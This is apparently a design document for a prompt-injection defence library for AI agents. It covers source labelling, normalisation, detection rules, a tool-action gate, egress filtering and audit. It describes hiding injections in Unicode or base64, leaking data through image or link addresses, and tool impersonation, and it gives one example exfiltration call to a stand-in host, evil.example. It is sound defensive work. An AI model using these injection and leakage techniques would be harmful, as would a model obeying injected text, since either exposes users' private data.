# 3. How it works

Each section covers the attack, the design choice, and how you would break it.

## Threat model

**The attacker can** write any text the agent will read, know this source code and the policy, try as often as they like, and fully control the model once it has read their text.

**The attacker cannot** type as the user, change the policy file, change the host application, or write to sources the policy marks `internal`.

**We protect** private data from leaving, and state from changing, unless the user chose the target. We do not protect the *truth* of what the model says.

## Labels: the foundation

Code: [`labels.py`](labels.py)

Every piece of text is labelled when it arrives, from facts the application knows:

| Label | Meaning | May choose a target? |
|---|---|---|
| `SYSTEM` | Written by the developer | Yes |
| `USER` | Typed by the user | Yes |
| `INTERNAL` | A system of record that outsiders cannot edit | Yes |
| `UNTRUSTED` | Anything else. This is the default | No |

The hard part is being honest about `INTERNAL`. A bank's transaction list looks official, but anyone who sends you one cent writes its subject line. Ask "who can write this?", not "whose server is it on?".

## Layer 1: normalise

Code: [`normalize.py`](normalize.py)

**Attack.** Hide the text from the filter, not from the model: invisible Unicode tags, zero-width characters, look-alike Cyrillic letters, base64, hidden HTML.

**Choice.** Produce several *views* of the text and scan them all. This is the old web-firewall lesson: if the filter and the target read the same bytes differently, attackers live in the gap.

**Care taken.** Zero-width joiners are correct spelling in Hindi and Persian and hold family emoji together, so they count as suspicious only inside Latin words. Real Russian text is never rewritten. A security tool that breaks for most of the world's languages will be switched off.

**Break it.** Invent an encoding that is not on the list. Models can follow many.

## Layer 2: detect

Code: [`rules.py`](rules.py), [`classifier.py`](classifier.py), [`detect.py`](detect.py)

**Attack.** Known patterns: cancelling instructions, faking a system message, hiding things from the user, asking for secrets.

**Choice.** Each rule targets a *function* an attack needs, not one famous sentence, and returns evidence a human can read. A score of 0.5 flags the text; 0.8 withholds it from the model.

An optional statistical classifier is included but **off by default**, because testing showed it was not worth its false alarms. [The numbers are here](04-evaluation.md).

**Break it.** Ask politely. It works almost every time.

**So why keep it?** It removes noisy bulk attacks, gives analysts a signal, and lets the gate turn "ask a human" into "block" when the source was already flagged. It can only make a verdict stricter. It can never make one looser.

## Layer 3: the action gate

Code: [`gate.py`](gate.py), [`provenance.py`](provenance.py), [`policy.py`](policy.py)

This is the security boundary. A person writes down what each tool can do:

```toml
send_email = { effects = ["external"], targets = ["to", "cc", "bcc"] }
```

`targets` are the arguments that decide *where* or *on what* a tool acts. They are what an attacker must control to profit.

| Rule | Check | Result |
|---|---|---|
| G0 | The policy always wants a human for this tool | approve |
| G1 | The tool is not in the policy | block |
| G2 | The tool is read-only | allow |
| G3 | The tool is outside the task contract | block (approve if nothing untrusted was read) |
| G4 | A target was not chosen by the user or an internal source | approve, or block if its source was flagged |
| G5 | The tool changes state but has no target to check | approve |
| G6 | An outgoing message has a link the user never mentioned | approve |
| G7 | Private data, untrusted text and an outward action meet | adds a warning for the approver |
| G8 | A planted marker or live credential is in the arguments | block |
| G9 | Approval is needed but nobody is there | block |

If no untrusted text has been read, G4 to G6 do not apply: nobody but the user could be steering. Clean sessions are not slowed down.

**Details that matter**

- *A GET request can be a send.* `fetch_url("https://evil.example/?d=SECRET")` leaks through the address. Mark URL-fetching tools `external`.
- *An address in any argument is a destination.* If a tool quietly grows a `bcc` field that the policy does not list, a bare address in it is still checked.
- *Matching is on whole tokens.* `good.com` does not match `good.com.evil.net`.
- *Short values prove nothing.* "What happens on June 13?" must not authorise deleting file `13`. The benchmark exposed this bug.
- *What the assistant said earlier has no authority.* It may have been repeating the attacker.

**The task contract.** If you know which tools a task needs, pass `contract=["send_email"]`. Fix it before any untrusted text is read. In the benchmark, this turned most "ask a human" results into outright blocks.

**Break it.** Find an attack whose target the user really did name. See [limitations](05-limitations.md).

## Layer 4: egress

Code: [`egress.py`](egress.py)

**Attack.** Leak through the answer itself. An image address that contains private data is fetched as soon as it is displayed.

**Choice.** Remove images and embeds from hosts you have not allowed, in Markdown (inline and reference style), HTML and CSS. Remove links whose address contains private data from the session, including when it is base64 or percent encoded. Withhold answers that contain a live credential or the canary, a random marker planted in the system prompt.

**Break it.** Regular expressions cannot parse HTML perfectly. **Set a strict Content-Security-Policy in your front end too.** That is the real control; this layer is the backup.

## Layer 5: audit

Code: [`audit.py`](audit.py)

Each record contains the hash of the previous one, so an edit in the middle breaks everything after it. Records keep the *source* that triggered each decision, which is what an investigator needs. Logs include short excerpts of scanned text, so protect them like the data itself.

## Tool pinning

Code: [`pinning.py`](pinning.py)

Scan and lock whole tool definitions, not just descriptions: parameter names reach the model too. Two tools with the same name are also reported, because a second server may be impersonating the first.

## Principles, in short

1. Assume the model is hijacked, then ask what still holds.
2. Verdicts only get stricter. No rule cancels another.
3. Fail closed. Unknown tool, bad arguments, broken upstream: refuse.
4. A typo in a policy is an error, never a silent "read-only".
5. Every verdict gives a reason a person can act on.

Next: [Evaluation](04-evaluation.md)
